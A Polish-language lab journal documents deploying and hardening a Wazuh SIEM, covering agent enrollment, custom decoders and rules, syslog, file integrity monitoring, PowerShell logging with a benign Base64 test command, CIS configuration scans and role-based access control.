# Wazuh — dziennik pracy

Dokumentacja wdrożenia i ćwiczeń z Wazuh w laboratorium SecOpsLab.
Rolę Wazuha w całości projektu opisuje [README](../../README.md).

> Dokument żywy — uzupełniamy go w trakcie kolejnych ćwiczeń. Pola `<...>` i `TODO`
> wypełniamy rzeczywistymi wartościami z labu.

---

## Środowisko

| Parametr | Wartość |
|---|---|
| Wersja managera | `4.14.11` (all-in-one; `wazuh-control info`) |
| Host serwera | `labadmin@wazuh-srv` |
| Adres serwera `<WAZUH_IP>` | `192.168.180.142` (ens33, NAT/VMnet8) |
| Sieć | `192.168.180.0/24` (NAT) |
| Ścieżka instalacji | all-in-one (`wazuh-install.sh -a`) |
| Dashboard | `https://<WAZUH_IP>` |

### Maszyny

| Rola | Maszyna | System | Nazwa agenta | Grupa |
|---|---|---|---|---|
| Manager | Wazuh VM | Linux | — | — |
| Agent Linux | k3s-master | `4.14.11` | `lab-linux` | `linux` |
| Agent Windows | Windows 11 | Windows 11 Pro | `lab-win` | `windows` |

---

## Sesja 1 — środowisko bazowe, dwa agenty, awarie enrollment

Ćwiczenie Securitum: Wazuh all-in-one + agent Linux + agent Windows rejestrowane
hasłem, zdarzenia testowe i diagnoza trzech celowo zepsutych rejestracji.

Cel: **dwa agenty w stanie Active**, alerty testowe w dashboardzie, opisane trzy
awarie enrollment.

### Postęp

- [x] R — hasło rejestracji (`authd.pass`) i grupy `linux`, `windows`
- [x] Weryfikacja serwera (formularz 3.2)
- [x] F — zapora: porty 22, 443, 1514, 1515 (55000/9200 zamknięte)
- [x] L — agent Linux `lab-linux` na węźle k3s-master
- [x] W — agent Windows `lab-win` na Windows 11
- [x] K — oba agenty Active (`001 lab-linux`, `002 lab-win`)
- [x] T — zdarzenia testowe i alerty (5710 na lab-linux, 60122 na lab-win)
- [x] E — awarie enrollment E1 (adres), E2 (hasło), E3 (grupa)

### Przebieg

> Tu notujemy, co faktycznie wpisaliśmy i co pokazał system. Kolejne kroki
> dopisujemy w miarę pracy.

#### Krok R — hasło rejestracji i grupy

Wygenerowano hasło rejestracji (`openssl rand -hex 16` → `authd.pass`), włączono
`use_password=yes`, zrestartowano managera i utworzono grupy.

Wynik:
- log: `Accepting connections on port 1515. Using password specified on file: etc/authd.pass` ✔
- grupy: `default (1)`, `linux (0)`, `windows (0)` ✔

Hasło rejestracji zapisane w menedżerze haseł (nie w repo).

![Krok R — hasło rejestracji i grupy](./screeny/sesja1/r-haslo-i-grupy.png)

#### Weryfikacja serwera (formularz 3.2)

Usługi 4× active, Filebeat `talk to server... OK`, indexer `green`, indeks alertów
z dzisiejszą datą, certyfikat ważny do 2036, czas zsynchronizowany. Token API (05)
pominięty (brak hasła API). Znalezisko: API 55000 wystawione na `0.0.0.0` → zamknięte
w kroku F.

![Weryfikacja 01-03](./screeny/sesja1/weryfikacja-01-03.png)
![Weryfikacja 06-08-09](./screeny/sesja1/weryfikacja-06-08-09.png)

#### Krok F — zapora

Włączono `ufw` z regułami dla 22, 443 i 1514:1515. Porty 55000 (API) i 9200 (indexer)
nie są otwarte → niedostępne z sieci, działają tylko lokalnie.

![Krok F — zapora](./screeny/sesja1/krok-f-zapora.png)

#### Krok L — agent Linux

```text
TODO
```

#### Krok W — agent Windows

Agent na Windows 11 zainstalowany przez MSI (`msiexec /i … WAZUH_MANAGER …
WAZUH_AGENT_NAME=lab-win WAZUH_AGENT_GROUP=windows`), usługa `WazuhSvc` wystartowana
(`NET START WazuhSvc` → Running). W logu agenta:
`(4102): Connected to the server ([192.168.180.142]:1514/tcp)` + `Agent is now online` ✔.

Pułapka: tuż po rejestracji agent przez kilka sekund pokazywał się jako
`Never connected` (enrollment 1515 OK, połączenie danych 1514 jeszcze nie) — po
chwili przeszedł w `Active`. Pełny opis: [Wazuh-Instrukcja.md → Krok W](./Wazuh-Instrukcja.md).

#### Krok K — weryfikacja agentów

`sudo /var/ossec/bin/agent_control -l` → oba agenty **Active**:
`001 lab-linux` i `002 lab-win`. Kolumna `IP: any` = ograniczenie adresu z
rejestracji (bez `WAZUH_AGENT_IP`), nie bieżący adres.

![Krok K — oba agenty Active](./screeny/sesja1/krok-w-agenty-active.png)

#### Krok T — zdarzenia testowe

Wywołaliśmy kontrolowane nieudane logowania na obu agentach i odnaleźliśmy je
w Threat Hunting (dashboard) oraz w `alerts.log`.

- **lab-linux (001):** `ssh secopslab_zlyuser@localhost` → reguła **5710** „sshd:
  Attempt to login using a non-existent user", poziom 5, `Src IP 127.0.0.1`,
  host `k3s-master`.
- **lab-win (002):** nieudane logowanie nieistniejącego użytkownika
  (`Start-Process cmd.exe -Credential …`) → Windows Event **4625**, reguła
  **60122** „Logon Failure - Unknown user or bad password", poziom 5.

Pułapki i wnioski:
- **Rotacja `alerts.log`:** plik archiwizuje się o północy do
  `/var/ossec/logs/alerts/YYYY/Mon/` — stare testy znikają z bieżącego pliku.
- **Czas UTC vs lokalny:** zdarzenia Windows w `alerts.log` są w UTC; VM była
  +1h, więc test z `09:09` lokalnie figurował jako `08:09`. Warto o tym pamiętać
  przy korelacji po czasie.
- **`Win+L` w VMware** przechwytuje host — do testu logowania na gościu użyliśmy
  `Start-Process -Credential` (działa w tle, bez blokowania ekranu).
- **Korelacja:** wiele nieudanych prób na serwerze dało regułę **2502** (level 10)
  „User missed the password more than one time" — Wazuh sam podniósł wagę.

![Krok T — lab-linux (5710)](./screeny/sesja1/krok-t-linux-events.png)
![Krok T — lab-win (60122)](./screeny/sesja1/krok-t-windows-events.png)

#### Krok E — awarie enrollment

Trzy celowo zepsute rejestracje przez `agent-auth` na lab-linux (nazwa
`lab-linux-test`, żeby nie ruszać działającego agenta). Każda dała **inny** błąd —
pełna tabela w [formularzu 3.4](./Wazuh-Formularz.md).

- **E1 — zły adres** (`-m 192.168.180.199`): `ERROR: (1208): Unable to connect to
  enrollment service`. Serwer **milczy** — żądanie nie dotarło.
- **E2 — złe hasło**: `ERROR: Invalid password. Unable to add agent (from manager)`.
  Serwer **odpowiada** i odrzuca.
- **E3 — zła grupa** (`-G grupa-ktorej-nie-ma`): `ERROR: Invalid group: … (from
  manager)`.

Wniosek: **serwer milczy → problem sieci/adresu (E1); `(from manager)` → dotarłeś,
ale coś odrzucił (E2/E3)**. Hasło przy E3 wczytane przez `read -rs`, żeby nie trafiło
do historii powłoki.

![E1 — zły adres (1208)](./screeny/sesja1/krok-e1-zly-adres.png)
![E3 — zła grupa](./screeny/sesja1/krok-e3-zla-grupa.png)

---

## Sesja 2 — zaawansowana detekcja: agentless, syslog, dekodery, reguły, FIM, PowerShell

Ćwiczenie Securitum (Sesja 2): rozbudowa Wazuha o **własną logikę wykrywania** —
monitoring bez agenta, odbiór syslog, pisanie dekoderów i reguł, FIM w czasie
rzeczywistym i logowanie PowerShell. Przykładowe adresy ze szkolenia (`10.0.50.x`)
zaadaptowane do labu (`192.168.180.x`).

Cel: samodzielnie skonfigurować i **zweryfikować w dashboardzie** każdy mechanizm —
od surowego logu do alertu.

### Środowisko (dodatki Sesji 2)

| Rola | Maszyna | Adres | Uwaga |
|---|---|---|---|
| Manager | `wazuh-srv` | `192.168.180.142` | odbiera agentless i syslog |
| Host agentless / źródło syslog | `k3s-worker-1` | `192.168.180.52` | monitorowany przez SSH, bez agenta; wysyła też logi na `:514` |
| Agent Windows | `lab-win` | — | FIM realtime + PowerShell 4104 |

### Postęp

- [x] Ćw.1 — agentless (SSH integrity check) na `k3s-worker-1`
- [x] Ćw.2 — odbiór syslog na porcie `514/tcp`
- [x] Ćw.3 — własny dekoder `example` (program_name + pola)
- [x] Ćw.4 — własne reguły: `100337`, `100338` (rodzic–dziecko), nadpisanie `5710`
- [x] Ćw.5 — syslog end-to-end (realny log przez sieć → alert w dashboardzie)
- [x] Ćw.6 — FIM realtime na `lab-win` (added / modified / deleted)
- [x] Ćw.7 — PowerShell Script Block Logging (4104) — wykryte przez regułę `91837`
- [x] Ćw.8 — SCA / benchmark CIS — pełna pętla Blue Team (wykrycie → hardening w AD → ponowny skan)

### Ćw.1 — Agentless (monitoring bez agenta)

Monitorowanie maszyny, na której **nie można** (lub nie chcemy) instalować agenta —
Wazuh loguje się po SSH i porównuje stan plików. Blok w `ossec.conf` managera:

```xml
<agentless>
  <type>ssh_integrity_check_linux</type>
  <frequency>300</frequency>
  <host>wazuh-agentless@192.168.180.52</host>
  <state>periodic</state>
  <arguments>/bin /etc /sbin</arguments>
</agentless>
```

Rejestracja hosta: `/var/ossec/agentless/register_host.sh` (zapisuje poświadczenie
do `.passlist`, Base64). Klucz SSH generowany dla użytkownika `wazuh`
(`sudo -u wazuh ssh-keygen …`) i wgrany na hosta.

**Weryfikacja:** w `ossec.log` wpis `Test passed for 'wazuh-agentless@192.168.180.52'`
oraz `INFO: Starting/Finished`. Zmiana pliku na hoście (`echo … | sudo tee -a
/etc/<plik>`) → alert `syscheck_integrity_changed` (reguły 550/554).

**Pułapka (expect):** agentless działa na skryptach `expect` — na świeżym Ubuntu
`expect` nie było, log pokazywał `Expect command not found (127)`. Naprawa:
`apt install -y expect` + restart managera.

**Pułapka (gdzie szukać alertu):** zdarzenia agentless **nie** mają osobnego agenta
— trafiają pod `agent.name: wazuh-srv` (`agent.id 000`), a host rozpoznaje się po
polu `agentless.host` (`192.168.180.52`). Bare-term `demko` w Discover nie trafiał;
`agentless.host : "192.168.180.52"` zwrócił komplet. Przy wielu takich hostach
filtruje się właśnie po `agentless.host`.

### Ćw.2 — Odbiór syslog (port 514)

Przyjmowanie logów od urządzeń, które nie mają agenta (firewalle, switche, routery).
Blok w `ossec.conf`:

```xml
<remote>
  <connection>syslog</connection>
  <port>514</port>
  <protocol>tcp</protocol>
  <allowed-ips>192.168.180.0/24</allowed-ips>
</remote>
```

`allowed-ips` zawęża nadawców do sieci labu (syslog po TCP jest bez
uwierzytelnienia — inaczej każdy mógłby wstrzykiwać logi). Weryfikacja nasłuchu:
`ss -tlnp | grep 514` → `0.0.0.0:514 wazuh-remoted`.

### Ćw.3 — Własny dekoder

Dekoder wyłuskuje pola z surowego logu aplikacji, której Wazuh nie zna. Plik
`/var/ossec/etc/decoders/local_decoder.xml`:

```xml
<decoder name="example">
  <program_name>example</program_name>
</decoder>
<decoder name="example-fields">
  <parent>example</parent>
  <regex>^test connection from (\S+) via (\S+)</regex>
  <order>srcip, protocol</order>
</decoder>
```

Dekoder-rodzic łapie po `program_name`, dziecko wyciąga pola: `(\S+)` = grupa
przechwytująca (ciąg bez spacji), a `<order>` nadaje im nazwy — użyto **standardowych**
`srcip`/`protocol`, żeby dostać za darmo mapy GeoIP, filtry i korelację.

Test: `/var/ossec/bin/wazuh-logtest` (lub GUI → **Ruleset Test**) — trzy fazy:
Phase 1 (pre-decoding: `program_name`), Phase 2 (dekodowanie: `srcip`, `protocol`),
Phase 3 (reguły).

**Pułapka (format daty):** pre-decoding RFC 3164 wymaga dnia dopełnionego do dwóch
znaków. `Dec 5 …` (jedna spacja) → „No decoder matched" (Phase 1 nie wyciągał
`program_name`). `Dec  5 …` (dwie spacje) → działa. Zasada diagnozy: gdy dekoder nie
łapie, **najpierw sprawdź Phase 1** — czy jest `program_name`.

### Ćw.4 — Własne reguły

Plik `/var/ossec/etc/rules/local_rules.xml`. Własne ID **od 100000 w górę**
(kolizja ID = cicha awaria, bez błędu). Poziomy 0 (ignorowane) → 16; od 12 w górę
Wazuh wysyła maila (`rule.mail: true`).

**4a — reguła na dekoderze (log → alert):**
```xml
<rule id="100337" level="7">
  <decoded_as>example</decoded_as>
  <description>Test connection from $(srcip) via $(protocol)</description>
</rule>
```
`$(srcip)` / `$(protocol)` wstrzykują wyłuskane pola do opisu alertu.

**4b — rodzic → dziecko (`if_sid` + warunek, eskalacja):**
```xml
<rule id="100338" level="12">
  <if_sid>100337</if_sid>
  <srcip>192.168.1.1</srcip>
  <description>Połączenie z oznaczonego hosta $(srcip) — ESKALACJA!</description>
</rule>
```
Dziecko sprawdza się **tylko** po rodzicu i podbija poziom, gdy `srcip` z czarnej
listy. Weryfikacja (Ruleset Test): log z `192.168.1.1` → reguła **100338**, level
**12**, `mail: true`; log z innego adresu → tylko **100337**, level **7**,
`mail: false`. Ten sam typ logu, kontekst decyduje o wadze.

**4c — nadpisanie gotowej reguły (`overwrite="yes"`):**
```xml
<rule id="5710" level="10" overwrite="yes">
  <if_sid>5700</if_sid>
  <match>illegal user|invalid user</match>
  <description>sshd: Proba logowania na nieistniejacego uzytkownika [NADPISANE - lab, level 10]</description>
</rule>
```
Zmiana poziomu gotowej reguły z ruleset **bez** edycji plików w `/var/ossec/ruleset/`
(te nadpisuje aktualizacja). Warunki `if_sid`/`match` trzeba odtworzyć 1:1 — oryginał
podejrzeć wcześniej w **Server management → Rules** (szukaj `5710`). Test linią sshd
`… Invalid user admin from 10.0.0.5 port 2222 ssh2` → Phase 3: `5710`, level `10`.

### Ćw.5 — Syslog end-to-end (realny log przez sieć)

Różnica wobec Ruleset Test (symulacja offline): tu log faktycznie wchodzi przez
sieć → `wazuh-remoted` → dekoder → reguła → alert → indeks → dashboard. Wysyłka
z hosta `k3s-worker-1`:

```bash
logger -n 192.168.180.142 -P 514 -T --rfc3164 -t example "test connection from 192.168.1.1 via tcp"
```

Weryfikacja: w **Discover** (`wazuh-alerts-*`) `rule.id:100338` → alert level 12,
`data.srcip: 192.168.1.1`, `location: 192.168.180.52` (nadawca), `agent.name:
wazuh-srv` (odebrał manager — syslog nie zna „agentów").

Ta część zjadła najwięcej czasu — dwie realne przeszkody, obie opisane w
**Notatkach** poniżej: **(1)** `ufw` blokujący 514, **(2)** `logger` wysyłający
format **RFC 5424** zamiast oczekiwanego przez Wazuha **RFC 3164**.

### Ćw.6 — FIM realtime (File Integrity Monitoring)

„Kamera" na plikach: Wazuh robi odcisk (hash) i alarmuje przy dodaniu/zmianie/
usunięciu. Na agencie `lab-win`, w bloku `<syscheck>` pliku
`C:\Program Files (x86)\ossec-agent\ossec.conf`:

```xml
<directories realtime="yes" report_changes="yes" check_all="yes">C:\lab-fim</directories>
```

- `realtime="yes"` — reakcja w sekundy (Windows: FileSystemWatcher)
- `report_changes="yes"` — pokazuje **co** się zmieniło (różnica treści)
- `check_all="yes"` — hash, rozmiar, uprawnienia, właściciel, daty

Po `Restart-Service WazuhSvc` i operacjach na pliku — trzy typy alertów:

| Operacja | `syscheck.event` | Reguła |
|---|---|---|
| dodanie | `added` | 554 |
| zmiana | `modified` | 550 (z `syscheck.diff` — treścią zmiany) |
| usunięcie | `deleted` | 553 |

**Pułapka (jak czytać usunięcie):** zdarzenie `deleted` **nadal** zawiera
`sha1_after` (ostatni znany odcisk pliku), więc na liście wygląda jak „plik istnieje".
Usunięcie rozpoznaje się po polu **`syscheck.event: deleted`**, nie po braku hasha.
Dodatkowo domyślny widok Discover pokazuje surowy `_source` — warto dodać kolumny
`rule.id`, `rule.description`, `syscheck.event`, `syscheck.path` (⊕ przy polu),
albo używać **Threat Hunting → Events** (kolumny gotowe).

### Ćw.7 — PowerShell Script Block Logging (Event 4104)

4104 loguje **treść** każdego wykonanego bloku PowerShell — nawet rozkodowaną z
Base64 (MITRE T1059.001, ataki „fileless").

**Krok 1 — włączenie polityki (rejestr, odpowiednik GPO):**
```powershell
$p = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
New-Item -Path $p -Force | Out-Null
Set-ItemProperty -Path $p -Name EnableScriptBlockLogging -Value 1
```

**Krok 2 — zbieranie kanału przez agenta** (`ossec.conf`, blok `<localfile>` na
najwyższym poziomie, przed `</ossec_config>`):
```xml
<localfile>
  <location>Microsoft-Windows-PowerShell/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
```

**Krok 3 — test (udawany atak — zaciemniony Base64):**
```powershell
$cmd = 'Write-Output "SecOpsLab test 4104"'
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
powershell -EncodedCommand $enc
```

Weryfikacja: `data.win.system.eventID:4104 AND agent.name:lab-win` → pole
`data.win.eventdata.scriptBlockText` zawiera **rozkodowaną** komendę. Pointa:
zaciemnianie Base64 nie ukrywa niczego przed 4104 (PowerShell loguje to, co
faktycznie wykonuje, już po dekodowaniu).

**Co wykryło (weryfikacja):** benign test 4104 ma poziom `0`, więc **nie trafia**
do `wazuh-alerts-*` (tam są tylko alerty). Zadziałała domyślna reguła **`91837`**
„Possible string execution as code" (poziom 4, MITRE **T1059.001**) na podejrzanym
`DownloadString` — alert z polem `data.win.eventdata.scriptBlockText`. Dekoder
zdarzeń Windows to **`windows_eventchannel`** (nie `json` — mylące było to, że
syntetyczny JSON w Ruleset Test dekodował się jako `json`; realne zdarzenia z
kanału idą przez `windows_eventchannel`, co potwierdził `archives.json`).

**Pobranie realnego logu do budowy reguły (technika):** żeby mieć surowy event do
analizy, włącza się na chwilę archiwizację wszystkiego — `<logall>yes` i
`<logall_json>yes` w `ossec.conf` managera → każde zdarzenie (nie tylko alerty)
ląduje w `/var/ossec/logs/archives/archives.json`. Stamtąd kopiuje się realny
`_source` do Ruleset Test / `wazuh-logtest`. Po diagnozie archiwa **wyłącza się z
powrotem** (rosną bardzo szybko). Na Windows odpowiednik „skąd wziąć log" to
`Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' | ? Id -eq 4104`.

### Ćw.8 — SCA / benchmark CIS (pełna pętla Blue Team)

**SCA (Security Configuration Assessment)** to okresowy audyt konfiguracji agenta
pod kątem polityk (tu: benchmark **CIS Microsoft Windows 11 Enterprise**). Różni
się od reguł/alertów: reguły reagują na **zdarzenia w czasie**, SCA sprawdza
**stan ustawień** (hasła, usługi, rejestr, uprawnienia) i co jakiś czas liczy
wynik zgodności. GUI: **Endpoints → `lab-win` → Configuration assessment** (dawniej
Security configuration assessment).

**Start — stan wyjściowy:** skan CIS na `lab-win` dał **~24%** zgodności
(ok. 117 passed / 356 failed). Każdy check ma ID, tytuł, opis, uzasadnienie i
*Rationale/Remediation* — czyta się go jak gotową instrukcję hardeningu.

**Pętla Blue Team na przykładzie checka `26003` „Ensure 'Minimum password length'
is set to '14 or more character(s)'":**

1. **Wykrycie:** SCA pokazał `26003` jako **Failed** (polityka haseł za słaba).
2. **Naprawa — w AD, nie lokalnie:** `lab-win` jest w domenie `lab.example.local`,
   więc politykę haseł wymusza się przez GPO na kontrolerze (`DC01`):
   **Default Domain Policy** → *Computer Configuration → Policies → Windows Settings
   → Security Settings → Account Policies → Password Policy* →
   **Minimum password length = 14** (przy okazji: history 24, max age 365, min age 1,
   complexity Enabled).
   **Pułapka:** polityka haseł dla kont domenowych działa tylko z GPO podpiętego na
   **korzeniu domeny** (Default Domain Policy), nie z GPO na zwykłym OU.
3. **Propagacja i weryfikacja:** `gpupdate /force` na `lab-win`, potem
   `net accounts` potwierdza `Minimum password length: 14`.
4. **Ponowny skan:** `Restart-Service WazuhSvc` (wymusza natychmiastowy re-scan SCA)
   → check **`26003` = Passed**. Wynik całości podniósł się do **118 passed /
   355 failed**.

To domknięcie pełnego cyklu obrony: **SCA wykrył lukę → naprawa w źródle (GPO w AD)
→ SCA potwierdził zamknięcie**. Reszta 355 „Failed" to backlog hardeningu do
systematycznego zamykania (wiele z nich to świadome decyzje labu albo wymaga
dodatkowych GPO/ustawień rejestru).

### Notatki i pułapki Sesji 2

> Najcenniejsza część — realne przeszkody i jak je rozwiązaliśmy.

- **expect przy agentless:** skrypty agentless są oparte na `expect`; brak pakietu →
  `Expect command not found (127)`. Naprawa: `apt install -y expect`.
- **Timeout startu indexera:** `wazuh-indexer` padał z `start operation timed out`
  (OpenSearch startuje wolniej niż domyślny timeout systemd; RAM i dysk były OK).
  Naprawa: drop-in `/etc/systemd/system/wazuh-indexer.service.d/timeout.conf` z
  `[Service]\nTimeoutStartSec=600`, `daemon-reload`, `reset-failed`, restart.
- **Agentless pod `agent.name: wazuh-srv`:** zdarzenia bez agenta nie mają osobnego
  agenta w dashboardzie — filtruje się po `agentless.host`, nie po `agent.name`.
- **Data RFC 3164 (dwie spacje):** pre-decoding wymaga dnia dopełnionego spacją
  (`Dec  5`, nie `Dec 5`). Przy „No decoder matched" sprawdzaj **najpierw Phase 1**.
- **Firewall vs syslog:** `ufw` domyślnie blokował `514/tcp` — log dochodził do
  sieci, ale nie do remoted. Naprawa (least privilege):
  `ufw allow from 192.168.180.0/24 to any port 514 proto tcp`. Dwie warstwy tego
  samego ograniczenia: firewall + `allowed-ips` w konfiguracji.
- **RFC 5424 vs RFC 3164 (klucz Ćw.5):** `logger` domyślnie wysyłał **RFC 5424**
  (`<13>1 2026-12-08T… host example - - [structured data] …`), a domyślny
  pre-dekoder Wazuha rozumie **RFC 3164** (`<13>Mon DD HH:MM:SS host example: …`).
  Efekt: log dochodził (potwierdzone `tcpdump -A 'tcp port 514'`), ale `program_name`
  nie był wyłuskiwany → zero alertu. Naprawa: flaga **`--rfc3164`** w `logger`.
  Rozpoznanie 5424 „na oko": cyfra wersji `1` po `<pri>`, data ISO 8601, dane
  strukturalne w `[ ]`. W produkcji dla 5424 pisze się osobny dekoder.
- **`tcpdump -A` jako pierwszy krok diagnozy syslog:** „czy log w ogóle dociera i
  jak wygląda?" — zanim zacznie się debugować dekodery. To rozstrzygnęło Ćw.5.
- **Umiejscowienie bloków w `ossec.conf`:** wpis musi trafić do **swojego** bloku
  (`<syscheck>` dla FIM, `<localfile>` dla logów) i **wewnątrz** `<ossec_config>…
  </ossec_config>`. Dwukrotnie wpis wylądował źle (w `<client>` zamiast `<syscheck>`;
  za `</ossec_config>`) i był ignorowany.
- **FIM `deleted` trzyma `sha1_after`:** usunięcie rozpoznaje się po
  `syscheck.event: deleted`, nie po braku hasha. Discover domyślnie pokazuje surowy
  `_source` — dodanie kolumn robi z tego czytelną tabelę.
- **`decoded_as` dla zdarzeń Windows = `windows_eventchannel`** (nie `json`). Mylące
  było to, że syntetyczny JSON w Ruleset Test dekodował się jako `json`; realne
  zdarzenia z kanału eventchannel idą przez `windows_eventchannel` (potwierdzone w
  `archives.json` i przez Sesję 1: `4625 → 60122`).
- **Archiwa (`logall`/`logall_json`) jako narzędzie debugu:** włączane **na chwilę**,
  żeby złapać surowy `_source` realnego zdarzenia (nie tylko alertu) do budowy
  reguły, po czym **wyłączane** — `archives.json` rośnie bardzo szybko.
- **Poziom 0 nie jest alertem:** benign 4104 ma poziom `0`, więc nie trafia do
  `wazuh-alerts-*`. Mylące też bywają zapamiętane filtry w Discover (`rule.level: 15+`,
  `manager.name`) — potrafią ukryć wyniki, warto je czyścić przy „No results".
- **Hardening haseł domenowych = GPO na korzeniu domeny:** polityka haseł z Default
  Domain Policy; GPO podpięte na zwykłym OU nie zadziała na konta domenowe.

---

## Sesja 3 — hardening platformy: RBAC, API, zapora, SELinux, backup

Ćwiczenie Securitum (Część III): zabezpieczanie **samego Wazucha** — tożsamości,
uprawnienia, API, zapora, izolacja procesu i backup. Karta ćwiczeń:
[sesja3/Wazuh-Cwiczenia-Sesja3.md](./sesja3/Wazuh-Cwiczenia-Sesja3.md).

Cel: **minimalizacja powierzchni ataku i zero trust** — konta imienne z minimalnymi
uprawnieniami, zabezpieczone API, zapora wpuszczająca tylko konieczne, sprawdzalny backup.

> **Dwa niezależne systemy uprawnień (fundament całej sesji):**
> 1. **Indexer management → Security** — dostęp do **danych** (alerty w indeksie
>    OpenSearch): internal users, roles, DLS/FLS, tenants.
> 2. **Server management → Security** — dostęp do **API/appki Wazucha** (agenci,
>    reguły, konfiguracja): users, roles (`administrator`, `readonly`…), policies,
>    role mapping. To **osobny** świat — konto musi mieć wpis w **obu**, żeby i
>    widzieć dane, i obsłużyć appkę.

### Postęp

- [x] Ćw.1 — przegląd kont platformy (7 domyślnych internal users)
- [x] Ćw.2 — konto imienne analityka SOC (read-only): `soc-analityk` + rola `soc-ro`
- [x] Ćw.3 — `run_as: true` (już włączone) + mapowanie API `soc-ro-map → readonly` + rola `kibana_user`
- [x] Ćw.4 — DLS/FLS: `team-win-ro` + `analityk-win` (widzi tylko `lab-win`, bez `agent.ip`)
- [x] Ćw.5 — zabezpieczenie rejestracji agentów (`authd.pass`) — **zrobione wcześniej**
- [x] Ćw.6 — grupy agentów + `agent.conf` + `merged.mg`: `team-win` (lab-win+DC01), `sensors` (artex)
- [x] Ćw.7 — monitoring + powiadomienia: ntfy.sh (Custom webhook) + monitor `wysokie-alerty` (rule.level≥10)
- [x] Ćw.8 — API (token Bearer) + Dev Tools: JWT, konsola API, timeout tokenu 900→3600, przegląd `api.yaml`
- [x] Ćw.9 — zapora (ufw): zawężenie 22/443/1514:1515 z „Anywhere" do `192.168.180.0/24` (bez lockoutu)
- [x] Ćw.10 — AppArmor (profil complain) + backup konfiguracji + moduł zgodności (PCI DSS)

### Ćw.1 — przegląd kont platformy

**Indexer management → Security → Internal users** pokazał **7 domyślnych kont
technicznych**: `admin` (super-admin indeksera), `kibanaserver` (dashboard→indekser),
`kibanaro`, `logstash`, `readall`, `snapshotrestore` (backupy indeksu), `anomalyadmin`
(plugin Anomaly Detection). Żadne nie jest imienne.

**Wniosek/zasada:** `admin` zostaje awaryjny (nie usuwamy — usunięcie psuje platformę),
a do codziennej pracy robimy konto imienne z minimalnymi uprawnieniami (Ćw.2).

![Ćw.1 — domyślne internal users](./screeny/sesja3/cw1-internal-users.png)

### Ćw.2 — konto imienne analityka SOC (read-only)

Utworzone w **Indexer management → Security**:
- **Internal user:** `soc-analityk` (hasło w menedżerze haseł, nie w repo).
- **Rola `soc-ro`:** cluster `cluster_composite_ops`; index `wazuh-alerts-*` + `wazuh-*`
  → `read`; tenant `global_tenant` → Read only.
- **Role mapping:** `soc-analityk` → `soc-ro` (po **Users**, nie backend roles —
  backend roles są dla AD/LDAP/SSO).

![Ćw.2 — rola soc-ro (read na wazuh-*)](./screeny/sesja3/cw2-rola-soc-ro.png)
![Ćw.2 — mapowanie soc-analityk → soc-ro](./screeny/sesja3/cw2-mapped-users.png)

**Pułapka 1 — plugin Wazucha przechwytuje wszystkie strony.** Po zalogowaniu
`soc-analityk` **każdy** ekran dashboardu (Overview, Discover, Dev Tools) wyrzucał
„Something went wrong". Przyczyna: przy `run_as: true` appka próbuje wejść do **API
Wazucha** jako zalogowany user, a `soc-analityk` nie miał **żadnej roli API** →
błąd. To nie wina roli indeksera — to brak mapowania po stronie API (naprawiane w Ćw.3).

![Ćw.2 — pułapka: Something went wrong (brak roli API)](./screeny/sesja3/cw2-pulapka-something-went-wrong.png)

**Pułapka 2 — „There aren't any options" w Discover.** Wzorce indeksów (`wazuh-alerts-*`
jako saved object) siedzą w **tenancie admina**, a konto ma tylko `global_tenant` →
nie widzi wzorca. Nie błąd roli; do czystego dowodu odczytu lepiej użyć `curl`/API,
bo Dev Tools też blokuje plugin. Docelowo: udostępnić wzorzec w `global_tenant`.

![Ćw.2 — pułapka: brak data source w Discover](./screeny/sesja3/cw2-pulapka-brak-data-source.png)

### Ćw.3 — `run_as: true` + mapowanie roli API Wazucha

**`run_as` już było włączone** w `/usr/share/wazuh-dashboard/data/wazuh/config/wazuh.yml`
(aktywny blok hosta: `url https://127.0.0.1`, `port 55000`, `username wazuh-wui`,
`run_as: true`) — **bez edycji pliku i bez restartu dashboardu**. Kopia: `~/wazuh.yml.bak`
+ snapshot VM.

Znaczenie `run_as`: bez niego dashboard woła API zawsze jako `wazuh-wui` (admin) —
każdy zalogowany miałby pełne API. Z `run_as: true` API działa **w kontekście
zalogowanego użytkownika**, a jego uprawnienia wyznacza **role mapping** po stronie
Server management → Security.

**Mapowanie (Server management → Security → Roles mapping):** `soc-ro-map` →
rola **`readonly`** (ID 2; same `*_read_*`: agents, rules, decoders, sca, syscheck,
syscollector, cluster, mitre) dla użytkownika `soc-analityk`. Efekt docelowy:
analityk widzi pulpit Wazucha, ale nic nie zmienia.

![Ćw.3 — role API Wazucha (readonly = ID 2)](./screeny/sesja3/cw3-role-api-wazuch.png)
![Ćw.3 — role mapping soc-ro-map → readonly](./screeny/sesja3/cw3-role-mapping.png)

**Pułapka 3 — brak dostępu do `.kibana` (`kibana_user`).** Po mapowaniu `readonly`
appka **dalej** wyrzucała „Something went wrong", ale szczegóły pokazały prawdziwy
powód: `no permissions for [indices:data/read/search] ... User [name=soc-analityk,
backend_roles=[], requestedTenant=null]`. To **nie** błąd API — to indekser: appka
przy starcie czyta indeks **`.kibana`** (zapisane obiekty: wzorce, konfiguracja)
**poza** mechanizmem tenantów (`requestedTenant=null`), a `soc-ro` daje tylko `wazuh-*`
+ tenant. **Naprawa:** dołożyć kontu wbudowaną rolę **`kibana_user`** (Indexer
management → Security → Roles → `kibana_user` → Mapped users → dodać `soc-analityk`).
`kibana_user` daje dostęp do `.kibana*` (obsługa dashboardu), **nie** daje zapisu do
`wazuh-alerts` — dane bezpieczeństwa zostają tylko do odczytu.

**Wynik:** `soc-analityk` loguje się, widzi alerty (627 trafień w Discover) i appkę
Wazucha w trybie odczytu; nie może modyfikować danych bezpieczeństwa. ✔

![Ćw.3 — pułapka: no permissions for .kibana](./screeny/sesja3/cw3-pulapka-no-permissions.png)
![Ćw.3 — soc-analityk czyta alerty (Discover OK)](./screeny/sesja3/cw3-soc-analityk-discover-ok.png)

**Weryfikacja read-only wprost na indekserze (curl, z pominięciem dashboardu).**
Dev Tools dla tak okrojonego konta zwracał 404 na wszystko (proxy konsoli niedostępne —
to nie test uprawnień). Czysty dowód dał `curl` z serwera (`-u soc-analityk` bez hasła →
curl pyta interaktywnie, hasło nie trafia do historii):
- odczyt: `curl -sk -u soc-analityk 'https://127.0.0.1:9200/wazuh-alerts-*/_count'`
  → `{"count":48013,...}` ✔
